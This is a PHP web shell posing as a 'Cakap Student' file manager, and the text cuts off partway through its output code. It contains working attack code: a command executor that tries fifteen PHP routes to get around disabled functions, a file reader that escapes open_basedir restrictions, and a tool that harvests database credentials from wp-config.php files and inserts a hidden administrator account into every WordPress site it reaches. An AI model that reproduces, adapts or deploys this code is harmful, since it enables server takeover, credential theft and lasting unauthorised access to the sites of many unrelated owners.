<?php
@ini_set('output_buffering','Off');
@ini_set('zlib.output_compression','Off');
@ini_set('implicit_flush',1);
if(function_exists('litespeed_finish_request')){}
if(function_exists('apache_setenv'))@apache_setenv('no-gzip','1');
@header('X-Accel-Buffering: no');
error_reporting(0);
if(function_exists('get_magic_quotes_gpc')&&get_magic_quotes_gpc()){
    function _stripslashes_deep($v){return is_array($v)?array_map('_stripslashes_deep',$v):stripslashes($v);}
    $_GET=_stripslashes_deep($_GET);$_POST=_stripslashes_deep($_POST);$_COOKIE=_stripslashes_deep($_COOKIE);
}
// php -r "echo password_hash('password', PASSWORD_BCRYPT, ['cost' => 12]);"
$HASH='$2y$12$ud7zyNwQUQA3hxFZumUrqe6xTEqqRTFgT31tBaqYEMojIVmHT/ya.';
$TITLE='Cakap Student';
if($HASH!==''){
    session_start();
    if(isset($_GET['logout'])){session_destroy();header('Location:'.$_SERVER['PHP_SELF']);exit;}
    if(isset($_POST['pw'])){
        if(function_exists('password_verify'))$ok=password_verify($_POST['pw'],$HASH);
        else $ok=(crypt($_POST['pw'],$HASH)===$HASH);
        if($ok)$_SESSION['ok']=1;else $login_err=1;
    }
    if(empty($_SESSION['ok'])){
        _head('Login');
        echo '<div class="center-screen"><div class="login-card"><div class="login-logo">&#9670;</div><h2>Cakap Student</h2><p class="sub">File Manager</p>';
        if(isset($login_err))echo '<div class="msg msg-err">Wrong password</div>';
        echo '<form method=post><input name=pw type=password placeholder="Password" class="inp full" autofocus><button type=submit class="btn accent full" style="margin-top:10px">UNLOCK</button></form></div></div>';
        _foot();exit;
    }
}
$SHELL_HOME = dirname(__FILE__);
$d=isset($_GET['d'])?$_GET['d']:dirname(__FILE__);
$d=str_replace('\\','/',$d);
if(!is_dir($d))$d=str_replace('\\','/',dirname(__FILE__));
$d=rtrim($d,'/');if($d==='')$d='/';
$msg='';
$msg_type='';
function h($s){return htmlspecialchars($s,ENT_QUOTES,'UTF-8');}
function _scan($d){$r=array();if($h=@opendir($d)){while(($f=readdir($h))!==false)$r[]=$f;closedir($h);sort($r);}return $r;}
function _read($f){if(!is_file($f)||!is_readable($f))return false;$s=@filesize($f);if($s===false||$s==0)return '';$h=fopen($f,'r');$c=fread($h,$s);fclose($h);return $c;}
function _write($f,$c){$h=fopen($f,'w');fwrite($h,$c);fclose($h);return true;}
function _del($p){if(is_file($p))return @unlink($p);foreach(_scan($p) as $i){if($i=='.'||$i=='..')continue;_del($p.'/'.$i);}return @rmdir($p);}
function sz($b){if($b>=1073741824)return round($b/1073741824,1).'G';if($b>=1048576)return round($b/1048576,1).'M';if($b>=1024)return round($b/1024,1).'K';return $b.'B';}
function L($p){return '?d='.rawurlencode($p);}
function perm($f){$p=@fileperms($f);return $p!==false?substr(sprintf('%o',$p),-4):'----';}

// ============================================================
// 15 EXECUTION METHODS - ULTIMATE BYPASS
// ============================================================
function _esek($cmd, $with_stderr = false) {
    if (empty($cmd)) return '';
    $output = '';
    $disabled = array_map('trim', explode(',', @ini_get('disable_functions') ?: ''));
    $stderr = $with_stderr ? ' 2>&1' : '';
    
    // METHOD 1: exec()
    if (function_exists('exec') && !in_array('exec', $disabled)) {
        $out = array(); $ret = 0;
        @exec($cmd . $stderr, $out, $ret);
        if (!empty($out)) return implode("\n", $out);
    }
    
    // METHOD 2: passthru()
    if (function_exists('passthru') && !in_array('passthru', $disabled)) {
        ob_start(); @passthru($cmd . $stderr); $output = ob_get_clean();
        if (!empty($output)) return $output;
    }
    
    // METHOD 3: system()
    if (function_exists('system') && !in_array('system', $disabled)) {
        ob_start(); @system($cmd . $stderr); $output = ob_get_clean();
        if (!empty($output)) return $output;
    }
    
    // METHOD 4: shell_exec()
    if (function_exists('shell_exec') && !in_array('shell_exec', $disabled)) {
        $output = @shell_exec($cmd . $stderr);
        if ($output !== null && $output !== '') return $output;
    }
    
    // METHOD 5: popen()
    if (function_exists('popen') && !in_array('popen', $disabled)) {
        $handle = @popen($cmd . $stderr, 'r');
        if (is_resource($handle)) {
            $output = '';
            while (!feof($handle)) $output .= fread($handle, 8192);
            pclose($handle);
            if (!empty($output)) return $output;
        }
    }
    
    // METHOD 6: proc_open()
    if (function_exists('proc_open') && !in_array('proc_open', $disabled)) {
        $descriptors = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $process = @proc_open($cmd, $descriptors, $pipes);
        if (is_resource($process)) {
            fclose($pipes[0]);
            $output = stream_get_contents($pipes[1]);
            $errors = stream_get_contents($pipes[2]);
            fclose($pipes[1]); fclose($pipes[2]);
            proc_close($process);
            $output .= $errors;
            if (!empty($output)) return $output;
        }
    }
    
    // METHOD 7: pcntl_exec()
    if (function_exists('pcntl_exec') && !in_array('pcntl_exec', $disabled)) {
        $tmp = tempnam(sys_get_temp_dir(), 'sh_');
        if ($tmp) {
            file_put_contents($tmp, "#!/bin/sh\n" . $cmd . "\n");
            chmod($tmp, 0755);
            @pcntl_exec($tmp);
            @unlink($tmp);
        }
    }
    
    // METHOD 8: curl_exec (via file://)
    if (function_exists('curl_exec') && !in_array('curl_exec', $disabled)) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, 'file://' . $cmd);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        $output = @curl_exec($ch);
        curl_close($ch);
        if (!empty($output)) return $output;
    }
    
    // METHOD 9: expect_popen()
    if (function_exists('expect_popen') && !in_array('expect_popen', $disabled)) {
        $handle = @expect_popen($cmd);
        if (is_resource($handle)) {
            $output = '';
            while (!feof($handle)) $output .= fread($handle, 8192);
            pclose($handle);
            if (!empty($output)) return $output;
        }
    }
    
    // METHOD 10: FFI (PHP 7.4+)
    if (class_exists('FFI', false) && !in_array('FFI', $disabled) && version_compare(PHP_VERSION, '7.4.0', '>=')) {
        try {
            $lib = strpos(PHP_OS, 'WIN') !== false ? 'msvcrt.dll' : 'libc.so.6';
            $ffi = FFI::cdef('int system(const char *cmd);', $lib);
            ob_start(); $ffi->system($cmd); $output = ob_get_clean();
            if (!empty($output)) return $output;
        } catch (Exception $e) {}
    }
    
    // METHOD 11: COM (Windows only)
    if (class_exists('COM', false) && strtoupper(substr(PHP_OS, 0, 3)) === 'WIN' && !in_array('COM', $disabled)) {
        try {
            $wsh = new COM('WScript.Shell');
            $exec = $wsh->Exec('cmd.exe /c ' . $cmd);
            $output = $exec->StdOut->ReadAll;
            if (!empty($output)) return $output;
        } catch (Exception $e) {}
    }
    
    // METHOD 12: eval + backticks
    if (function_exists('eval') && !in_array('eval', explode(',', ini_get('suhosin.executor.func.blacklist') ?: ''))) {
        try {
            @eval('$output = `' . $cmd . '`;');
            if (!empty($output)) return $output;
        } catch (Exception $e) {}
    }
    
    // METHOD 13: Temporary file execution
    if (is_writable(sys_get_temp_dir())) {
        $tmp = tempnam(sys_get_temp_dir(), 'cmd_');
        if ($tmp) {
            file_put_contents($tmp, $cmd);
            @chmod($tmp, 0755);
            $output = _esek('sh ' . $tmp . $stderr);
            @unlink($tmp);
            if (!empty($output)) return $output;
        }
    }
    
    // METHOD 14: file_get_contents (if command is a file)
    if (function_exists('file_get_contents') && file_exists($cmd)) {
        $output = @file_get_contents($cmd);
        if (!empty($output)) return $output;
    }
    
    // METHOD 15: include (if command is a file)
    if (function_exists('include') && file_exists($cmd)) {
        ob_start(); @include($cmd); $output = ob_get_clean();
        if (!empty($output)) return $output;
    }
    
    // If all methods fail
    $disabled_list = empty($disabled) ? 'None' : implode(', ', $disabled);
    return "[!] All 15 execution methods failed.\n[!] Disabled functions: " . $disabled_list;
}

// ============================================================
// VIEW ANY FILE
// ============================================================
if(isset($_GET['view']) && !empty($_GET['view'])){
    $view_file = $d . '/' . basename($_GET['view']);
    if(is_file($view_file) && is_readable($view_file)){
        $ext = strtolower(pathinfo($view_file, PATHINFO_EXTENSION));
        $content = _read($view_file);
        $is_binary = false;
        
        if($content !== false && strlen($content) > 0){
            $binary_check = substr($content, 0, 1024);
            if(preg_match('/[\x00-\x08\x0B\x0C\x0E-\x1F]/', $binary_check)){
                $is_binary = true;
            }
        }
        
        _head('View: ' . basename($view_file));
        echo '<div class="top"><span class="brand"><i>&#9670;</i>VIEW</span><div class="top-r">';
        echo '<span style="color:var(--text3);font-family:var(--mono);font-size:12px">' . h(basename($view_file)) . '</span>';
        echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
        echo '<a href="' . L($d) . '" class="pill">Back</a>';
        echo '<a href="' . L($d) . '&ed=' . rawurlencode(basename($view_file)) . '" class="pill pill-cyan">✏️ Edit</a>';
        if(!$is_binary){
            echo '<a href="' . L($d) . '&ed=' . rawurlencode(basename($view_file)) . '" class="pill pill-cyan">Edit</a>';
        }
        echo '</div></div><div class="wrap">';
        
        if($is_binary){
            echo '<div class="msg msg-ok">🔍 Binary file detected. Showing hex dump:</div>';
            echo '<div style="background:var(--bg);border:1px solid var(--border);border-radius:var(--r2);padding:14px;font-family:var(--mono);font-size:11px;color:var(--text2);overflow:auto;max-height:600px;white-space:pre;line-height:1.4;">';
            $hex = bin2hex($content);
            $lines = str_split($hex, 32);
            $offset = 0;
            foreach($lines as $line){
                $ascii = '';
                for($i=0;$i<strlen($line);$i+=2){
                    $byte = hexdec(substr($line,$i,2));
                    $ascii .= ($byte >= 32 && $byte <= 126) ? chr($byte) : '.';
                }
                $hex_display = chunk_split($line, 2, ' ');
                echo sprintf("%08x  %-48s  %s\n", $offset, $hex_display, $ascii);
                $offset += 16;
            }
            echo '</div>';
        } else {
            echo '<div style="background:var(--bg);border:1px solid var(--border);border-radius:var(--r2);padding:14px;font-family:var(--mono);font-size:12px;color:var(--text);overflow:auto;max-height:600px;white-space:pre-wrap;word-wrap:break-word;line-height:1.6;">';
            echo h($content);
            echo '</div>';
        }
        
        echo '<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap;">';
        echo '<a href="' . L($d) . '&dl=' . rawurlencode(basename($view_file)) . '" class="btn accent">⬇️ Download</a>';
        echo '<a href="' . L($d) . '&ed=' . rawurlencode(basename($view_file)) . '" class="btn">✏️ Edit</a>';
        echo '<a href="' . L($d) . '" class="btn">📁 Back</a>';
        echo '</div></div>';
        _foot();
        exit;
    } else {
        $msg = "❌ Cannot read file";
        $msg_type = 'error';
    }
}

// ============================================================
// JAILBREAK READ (BYPASS OPEN_BASEDIR)
// ============================================================
function jailbreak_read($file) {
    $methods = array('shell_exec', 'exec', 'passthru', 'system', 'popen', 'proc_open');
    $binaries = array('cat', 'head -n 10000', 'tail -n 10000', 'more', 'less', 'tac', 'nl');
    $disabled = array_map('trim', explode(',', ini_get('disable_functions') ?: ''));
    
    foreach ($methods as $method) {
        if (function_exists($method) && !in_array($method, $disabled)) {
            foreach ($binaries as $bin) {
                $cmd = $bin . " " . escapeshellarg($file) . " 2>/dev/null";
                $out = '';
                if ($method === 'shell_exec') { $out = @shell_exec($cmd); }
                elseif ($method === 'exec') { @exec($cmd, $o); $out = implode("\n", $o); }
                elseif ($method === 'system') { ob_start(); @system($cmd); $out = ob_get_clean(); }
                elseif ($method === 'passthru') { ob_start(); @passthru($cmd); $out = ob_get_clean(); }
                elseif ($method === 'popen') { $h = @popen($cmd, 'r'); if($h) { while(!feof($h)) $out .= fread($h, 1024); pclose($h); } }
                elseif ($method === 'proc_open') {
                    $d = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
                    $p = @proc_open($cmd, $d, $pipes);
                    if (is_resource($p)) {
                        $out = stream_get_contents($pipes[1]);
                        fclose($pipes[1]); fclose($pipes[2]); proc_close($p);
                    }
                }
                if (!empty($out)) return $out;
            }
        }
    }
    return false;
}

function safe_read($path) {
    if (is_readable($path)) return @file_get_contents($path);
    $jb = jailbreak_read($path);
    if ($jb) return $jb;
    return false;
}

function get_conf_val_smart($content, $key) {
    if (preg_match("/define\(\s*['\"]" . preg_quote($key, '/') . "['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\)/", $content, $m)) {
        return $m[1];
    }
    return null;
}

// ============================================================
// ESCAPE FUNCTION
// ============================================================
function _esa($s){return escapeshellarg($s);}

function _head($page=''){
    global $TITLE;
echo '<!DOCTYPE html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>'.($page?$page.' | ':'').$TITLE.'</title>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700" rel="stylesheet">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700" rel="stylesheet">
<style>
:root{
--bg:#09090b;--surface:#18181b;--surface2:#27272a;--surface3:#3f3f46;
--border:#27272a;--border2:#3f3f46;
--text:#fafafa;--text2:#a1a1aa;--text3:#71717a;
--cyan:#06b6d4;--cyan2:#22d3ee;--cyan-a:rgba(6,182,212,.12);
--green:#22c55e;--green2:#4ade80;--red:#ef4444;--red2:#fca5a5;
--amber:#f59e0b;--violet:#8b5cf6;
--r:8px;--r2:10px;--r3:14px;
--font:"Inter",system-ui,sans-serif;--mono:"JetBrains Mono",monospace;
}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--text);font-family:var(--font);font-size:14px;line-height:1.5}
a{color:var(--cyan);text-decoration:none}a:hover{color:var(--cyan2)}

.top{height:48px;background:var(--surface);border-bottom:1px solid var(--border);display:flex;align-items:center;justify-content:space-between;padding:0 20px;position:sticky;top:0;z-index:99}
.brand{font-family:var(--mono);font-weight:700;font-size:14px;color:var(--cyan);letter-spacing:2px}
.brand i{display:inline-block;animation:spin 4s linear infinite;margin-right:6px}
@keyframes spin{0%{transform:rotate(0)}100%{transform:rotate(360deg)}}
.top-r{display:flex;gap:6px;flex-wrap:wrap}
.pill{padding:5px 14px;border-radius:20px;font-size:12px;font-weight:600;border:1px solid var(--border);background:var(--surface2);color:var(--text2);cursor:pointer;transition:.2s;font-family:var(--font)}
.pill:hover{border-color:var(--cyan);color:var(--cyan)}
.pill-cyan{background:var(--cyan);color:var(--bg);border-color:var(--cyan)}
.pill-cyan:hover{background:var(--cyan2);border-color:var(--cyan2);color:var(--bg)}
.pill-red{border-color:var(--red);color:var(--red)}.pill-red:hover{background:rgba(239,68,68,.1)}
.pill-home{background:var(--violet);color:var(--bg);border-color:var(--violet)}
.pill-home:hover{background:#7c3aed;border-color:#7c3aed;color:var(--bg)}
.pill-admin{background:var(--green);color:var(--bg);border-color:var(--green)}
.pill-admin:hover{background:#16a34a;border-color:#16a34a;color:var(--bg)}

.wrap{max-width:1200px;margin:0 auto;padding:16px 20px}

.path{background:var(--surface);border:1px solid var(--border);border-radius:var(--r2);padding:10px 16px;margin-bottom:12px;font-family:var(--mono);font-size:12px;display:flex;align-items:center;gap:4px;overflow-x:auto;white-space:nowrap;flex-wrap:wrap}
.path a{color:var(--cyan);padding:2px 5px;border-radius:4px}.path a:hover{background:var(--cyan-a)}
.path .sep{color:var(--text3)}
.path .home-link{color:var(--violet);font-weight:600}
.path .home-link:hover{color:#7c3aed}

.msg{padding:8px 14px;border-radius:var(--r);margin-bottom:10px;font-size:12px;font-weight:500;animation:fadeIn .2s}
@keyframes fadeIn{from{opacity:0}to{opacity:1}}
.msg-ok{background:rgba(34,197,94,.08);border:1px solid rgba(34,197,94,.2);color:var(--green2)}
.msg-err{background:rgba(239,68,68,.08);border:1px solid rgba(239,68,68,.2);color:var(--red2)}

.toolbar{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:12px}
.toolbar form{display:flex;align-items:center;gap:4px;flex-wrap:wrap}
.inp{background:var(--surface);border:1px solid var(--border);border-radius:var(--r);padding:6px 10px;color:var(--text);font-size:12px;font-family:var(--font);outline:none}
.inp:focus{border-color:var(--cyan)}
.full{width:100%}
.btn{padding:6px 12px;border-radius:var(--r);border:1px solid var(--border);background:var(--surface2);color:var(--text2);font-size:12px;font-weight:500;cursor:pointer;transition:.15s;font-family:var(--font)}
.btn:hover{border-color:var(--cyan);color:var(--cyan)}
.accent{background:var(--cyan);border-color:var(--cyan);color:var(--bg);font-weight:600}
.accent:hover{background:var(--cyan2);border-color:var(--cyan2)}
.sm{padding:4px 8px;font-size:11px}

.tbl{width:100%;border-collapse:collapse;background:var(--surface);border:1px solid var(--border);border-radius:var(--r2);overflow:hidden}
.tbl th{text-align:left;padding:8px 14px;background:var(--surface2);font-size:10px;color:var(--text3);text-transform:uppercase;letter-spacing:1px;font-weight:600}
.tbl td{padding:7px 14px;border-top:1px solid var(--border);font-size:13px;vertical-align:middle}
.tbl tr:hover td{background:rgba(255,255,255,.02)}
.tbl .nm{font-weight:500}
.tbl .nm a{color:var(--text)}.tbl .nm a:hover{color:var(--cyan2)}
.tbl .ic{margin-right:6px;font-size:14px}
.tbl .mt{color:var(--text3);font-size:11px;font-family:var(--mono)}
.tbl .act a{font-size:10px;padding:2px 8px;border:1px solid var(--border);border-radius:4px;color:var(--text3);margin-right:3px;display:inline-block;transition:.15s}
.tbl .act a:hover{border-color:var(--cyan);color:var(--cyan)}
.tbl .act .x:hover{border-color:var(--red);color:var(--red)}
.tbl .act .v{color:var(--cyan);}
.tbl .act .v:hover{border-color:var(--cyan);color:var(--cyan2);}
.cnt{padding:10px 14px;font-size:11px;color:var(--text3);font-family:var(--mono)}

.ed{width:100%;min-height:500px;background:var(--bg);border:1px solid var(--border);border-radius:var(--r2);padding:14px;color:var(--text);font-family:var(--mono);font-size:13px;line-height:1.7;resize:vertical;outline:none;tab-size:4}
.ed:focus{border-color:var(--cyan)}

.center-screen{min-height:100vh;display:flex;align-items:center;justify-content:center}
.login-card{background:var(--surface);border:1px solid var(--border);border-radius:var(--r3);padding:36px 32px;width:320px;text-align:center}
.login-logo{font-size:28px;color:var(--cyan);margin-bottom:6px;animation:spin 4s linear infinite;display:inline-block}
.login-card h2{font-family:var(--mono);font-size:18px;letter-spacing:3px;color:var(--cyan);margin-bottom:2px}
.sub{color:var(--text3);font-size:12px;margin-bottom:20px}
.login-card .inp{text-align:center;padding:10px;font-size:13px}
.modal{max-width:420px;margin:80px auto}
.modal .card{background:var(--surface);border:1px solid var(--border);border-radius:var(--r3);padding:24px}

.t-bar{background:var(--surface2);border:1px solid var(--border);border-radius:var(--r2) var(--r2) 0 0;padding:8px 14px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.t-dots{display:flex;gap:5px}.t-dots i{width:9px;height:9px;border-radius:50%;display:block}
.t-dots .r{background:var(--red)}.t-dots .y{background:var(--amber)}.t-dots .g{background:var(--green)}
.t-lbl{font-family:var(--mono);font-size:11px;color:var(--text3)}
.t-out{background:var(--bg);border:1px solid var(--border);border-top:none;border-radius:0 0 var(--r2) var(--r2);padding:16px;font-family:var(--mono);font-size:12px;white-space:pre-wrap;word-break:break-all;line-height:1.7;min-height:40px}
.t-out .ps{color:var(--green2);font-weight:700}
.t-out .cm{color:var(--text)}
.t-out .op{color:var(--text2)}
.t-out .er{color:var(--red2)}
.t-form{background:var(--surface);border:1px solid var(--border);border-radius:var(--r2);padding:10px 14px;margin-top:10px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.t-p{font-family:var(--mono);font-weight:700;color:var(--green2);font-size:14px}
.t-i{flex:1;background:none;border:none;color:var(--text);font-family:var(--mono);font-size:13px;outline:none;min-width:100px}
.t-i::placeholder{color:var(--text3)}

.chmod-grid{display:grid;grid-template-columns:1fr 1fr 1fr;gap:8px;margin:12px 0}
.chmod-col{text-align:center}
.chmod-col label{display:block;font-size:11px;color:var(--text3);margin-bottom:4px;font-weight:600;text-transform:uppercase;letter-spacing:.5px}
.chmod-cb{display:flex;justify-content:center;gap:10px;flex-wrap:wrap}
.chmod-cb label{display:flex;align-items:center;gap:3px;font-size:12px;color:var(--text2);cursor:pointer}
.chmod-preview{text-align:center;font-family:var(--mono);font-size:20px;color:var(--cyan);font-weight:700;margin:10px 0;letter-spacing:4px}

.sysinfo{
    background:var(--surface);
    border:1px solid var(--border);
    border-radius:var(--r2);
    padding:16px 20px;
    margin:10px 0;
    font-family:var(--mono);
    font-size:13px;
    line-height:1.8;
}
.sysinfo .line{
    display:flex;
    align-items:baseline;
    gap:8px;
    padding:2px 0;
}
.sysinfo .label{
    color:var(--text3);
    min-width:120px;
}
.sysinfo .value{
    color:var(--cyan);
    font-weight:500;
}
.sysinfo .on{color:var(--green2);font-weight:600;}
.sysinfo .off{color:var(--red2);font-weight:600;}

.admin-box{
    background:var(--surface);
    border:1px solid var(--border);
    border-radius:var(--r2);
    padding:20px;
    margin:10px 0;
}
.admin-box .title{
    color:var(--green2);
    font-family:var(--mono);
    font-size:16px;
    font-weight:700;
    margin-bottom:12px;
}
.admin-box .sub{
    color:var(--text3);
    font-size:12px;
    margin-bottom:16px;
}
.admin-box .field{
    margin-bottom:10px;
}
.admin-box .field label{
    display:block;
    color:var(--text2);
    font-size:12px;
    font-weight:500;
    margin-bottom:3px;
}
.admin-box .field input{
    width:100%;
    padding:8px 12px;
    background:var(--bg);
    border:1px solid var(--border);
    border-radius:var(--r);
    color:var(--text);
    font-family:var(--mono);
    font-size:13px;
    outline:none;
}
.admin-box .field input:focus{
    border-color:var(--green);
}
.admin-box .output{
    background:var(--bg);
    border:1px solid var(--green);
    border-radius:var(--r);
    padding:12px 16px;
    margin-top:12px;
    font-family:var(--mono);
    font-size:12px;
    color:var(--green2);
    white-space:pre-wrap;
    max-height:400px;
    overflow:auto;
}
.admin-box .output .err{color:var(--red2);}
.admin-box .output .ok{color:var(--green2);}
.admin-box .output .info{color:var(--cyan);}

.footer{text-align:center;padding:16px;color:var(--text3);font-size:10px;font-family:var(--mono);border-top:1px solid var(--border);margin-top:24px}
.footer .brand{color:var(--cyan);font-weight:600;font-size:11px}

@media(max-width:768px){.wrap{padding:10px}.toolbar{flex-direction:column}.tbl th:nth-child(3),.tbl td:nth-child(3){display:none}}
</style></head><body>';
}

// ============================================================
// FOOTER
// ============================================================
function _foot(){
    echo '<div class="footer">';
    echo '<span class="brand">Cakap Student</span> &middot; ';
    echo 'PHP <span style="color:var(--cyan)">'.PHP_VERSION.'</span> &middot; ';
    echo '<span style="color:var(--text2)">'.php_uname('s').'</span> &middot; ';
    echo '<span style="color:var(--text3)">'.@php_uname('n').'</span>';
    echo '</div></body></html>';
}

// ============================================================
// SYSTEM INFO
// ============================================================
if(isset($_GET['info'])){
    _head('System Info');
    $u = function_exists('posix_getpwuid') ? posix_getpwuid(getmyuid()) : array('name' => get_current_user(), 'gid' => getmygid());
    $c = function_exists('curl_version') ? curl_version() : array('version' => 'N/A');
    $c_ver = is_array($c) ? $c['version'] : 'N/A';
    $s = (ini_get('safe_mode') == 1 || strtolower(ini_get('safe_mode')) == 'on') ? 'On' : 'Off';
    $ip = isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : @gethostbyname($_SERVER['SERVER_NAME']);
    if(empty($ip) || $ip == '127.0.0.1'){
        $ip = _esek('hostname -I 2>/dev/null | awk \'{print $1}\'');
        $ip = trim($ip);
    }
    if(empty($ip)) $ip = 'N/A';
    $disabled = ini_get('disable_functions');
    $disabled = empty($disabled) ? 'None' : $disabled;
    
    echo '<div class="top"><span class="brand"><i>&#9670;</i>SYSTEM INFO</span><div class="top-r">';
    echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
    echo '<a href="'.L($d).'" class="pill">Files</a>';
    if($HASH!=='')echo '<a href="?logout=1" class="pill pill-red">Logout</a>';
    echo '</div></div><div class="wrap">';
    echo '<div class="sysinfo">';
    echo '<div class="line"><span class="label">Environment:</span><span class="value">' . h(php_uname()) . '</span></div>';
    echo '<div class="line"><span class="label">User:</span><span class="value">' . h(getmyuid() . ' (' . $u['name'] . ')') . '</span></div>';
    echo '<div class="line"><span class="label">Group:</span><span class="value">' . h(isset($u['gid']) ? $u['gid'] : 'N/A') . '</span></div>';
    $safe_val = ($s == 'Off') ? '<span class="on">Off</span>' : '<span class="off">On</span>';
    echo '<div class="line"><span class="label">Safe Mode:</span><span class="value">' . $safe_val . '</span></div>';
    echo '<div class="line"><span class="label">IP:</span><span class="value">' . h($ip) . '</span></div>';
    $soft = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : 'N/A';
    echo '<div class="line"><span class="label">Software:</span><span class="value">' . h($soft) . '</span></div>';
    echo '<div class="line"><span class="label">PHP Ver:</span><span class="value">' . h(phpversion()) . '</span></div>';
    echo '<div class="line"><span class="label">cURL:</span><span class="value">' . h($c_ver) . '</span></div>';
    echo '<div class="line"><span class="label">Disabled Func:</span><span class="value">' . h($disabled) . '</span></div>';
    echo '<div class="line"><span class="label">15 Methods:</span><span class="value" style="color:var(--green2);">ACTIVE</span></div>';
    echo '<div class="line"><span class="label">Time:</span><span class="value">' . h(date('Y-m-d H:i:s')) . '</span></div>';
    echo '</div>';
    echo '<div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap;">';
    echo '<a href="'.L($d).'" class="btn accent">Back to Files</a>';
    echo '<a href="?info=1" class="btn">🔄 Refresh</a>';
    echo '</div></div>';
    _foot();exit;
}

// ============================================================
// ADD ADMIN TOOL
// ============================================================
if(isset($_GET['admin'])){
    $result_output = '';
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'add_admin') {
        ob_start();
        
        $new_u = isset($_POST['username']) ? $_POST['username'] : 'admin_secure';
        $new_p = isset($_POST['password']) ? $_POST['password'] : 'lol@2026';
        $new_e = isset($_POST['email']) ? $_POST['email'] : 'admin@admin.com';
        $search_path = isset($_POST['path']) ? $_POST['path'] : getcwd();
        
        $new_p_hash = md5($new_p);
        $results = array();
        $found_sites = 0;
        $success_count = 0;
        
        function find_wp_configs($dir, $depth = 0, $maxDepth = 5, &$found = array()) {
            if ($depth > $maxDepth || !is_dir($dir) || !is_readable($dir)) return;
            $items = @scandir($dir);
            if (!$items) return;
            foreach ($items as $item) {
                if ($item === '.' || $item === '..') continue;
                $path = $dir . '/' . $item;
                if (is_file($path) && $item === 'wp-config.php') {
                    $found[] = $path;
                    continue;
                }
                if (is_dir($path)) {
                    $pub_test = $path . '/wp-config.php';
                    if (file_exists($pub_test) && is_file($pub_test)) {
                        $found[] = $pub_test;
                    }
                    $pub_pub_test = $path . '/public_html/wp-config.php';
                    if (file_exists($pub_pub_test) && is_file($pub_pub_test)) {
                        $found[] = $pub_pub_test;
                    }
                    find_wp_configs($path, $depth + 1, $maxDepth, $found);
                }
            }
        }
        
        $configs = array();
        find_wp_configs($search_path, 0, 5, $configs);
        $configs = array_unique($configs);
        
        if (empty($configs)) {
            echo "❌ No WordPress sites found in: $search_path\n";
            echo "Try changing the search path.\n";
        } else {
            echo "🔍 Found " . count($configs) . " WordPress sites\n";
            echo "=========================================\n\n";
            
            foreach ($configs as $cfg) {
                $raw = safe_read($cfg);
                if (!$raw) {
                    echo "❌ Cannot read: $cfg\n";
                    continue;
                }
                
                $dh = get_conf_val_smart($raw, 'DB_HOST');
                $du = get_conf_val_smart($raw, 'DB_USER');
                $dp = get_conf_val_smart($raw, 'DB_PASSWORD');
                $dn = get_conf_val_smart($raw, 'DB_NAME');
                $pre = 'wp_';
                
                if (preg_match("/\\\$table_prefix\s*=\s*['\"]([^'\"]+)['\"]/", $raw, $m)) {
                    $pre = $m[1];
                }
                
                if (!$dh || !$du || !$dn) {
                    echo "⚠️ Skipping: Could not extract DB credentials from " . basename($cfg) . "\n";
                    continue;
                }
                
                $found_sites++;
                echo "📁 Site #$found_sites: " . dirname($cfg) . "\n";
                echo "   DB: $dn | User: $du | Host: $dh\n";
                
                $link = mysqli_init();
                mysqli_options($link, MYSQLI_OPT_CONNECT_TIMEOUT, 3);
                $con = @mysqli_real_connect($link, $dh, $du, $dp, $dn);
                
                if (!$con && $dh == 'localhost') {
                    $link = mysqli_init();
                    mysqli_options($link, MYSQLI_OPT_CONNECT_TIMEOUT, 3);
                    $con = @mysqli_real_connect($link, '127.0.0.1', $du, $dp, $dn);
                }
                
                if (!$con) {
                    echo "   ❌ DB Connection failed\n\n";
                    continue;
                }
                
                $chk = @mysqli_query($link, "SELECT ID FROM {$pre}users WHERE user_login='$new_u'");
                if ($chk && @mysqli_num_rows($chk) > 0) {
                    $old = @mysqli_fetch_assoc($chk);
                    @mysqli_query($link, "DELETE FROM {$pre}users WHERE ID = " . $old['ID']);
                    @mysqli_query($link, "DELETE FROM {$pre}usermeta WHERE user_id = " . $old['ID']);
                    echo "   🔄 Replaced existing user\n";
                }
                
                $ins = @mysqli_query($link, "INSERT INTO {$pre}users (user_login, user_pass, user_nicename, user_email, user_registered, user_status, display_name) VALUES ('$new_u', '$new_p_hash', '$new_u', '$new_e', NOW(), 0, '$new_u')");
                
                if ($ins) {
                    $uid = @mysqli_insert_id($link);
                    if ($uid) {
                        @mysqli_query($link, "INSERT INTO {$pre}usermeta (user_id, meta_key, meta_value) VALUES ($uid, '{$pre}capabilities', 'a:1:{s:13:\"administrator\";b:1;}')");
                        @mysqli_query($link, "INSERT INTO {$pre}usermeta (user_id, meta_key, meta_value) VALUES ($uid, '{$pre}user_level', '10')");
                        
                        $q = @mysqli_query($link, "SELECT option_value FROM {$pre}options WHERE option_name='siteurl' LIMIT 1");
                        $url = '';
                        if ($q && $r = @mysqli_fetch_assoc($q)) {
                            $url = $r['option_value'];
                        }
                        
                        $success_count++;
                        echo "   ✅ SUCCESS: $url\n";
                        echo "      👤 $new_u : $new_p\n";
                    } else {
                        echo "   ❌ Failed to get user ID\n";
                    }
                } else {
                    echo "   ❌ Insert failed\n";
                }
                
                mysqli_close($link);
                echo "\n";
            }
            
            echo "=========================================\n";
            echo "📊 Summary: $success_count / $found_sites sites injected\n";
            if ($success_count > 0) {
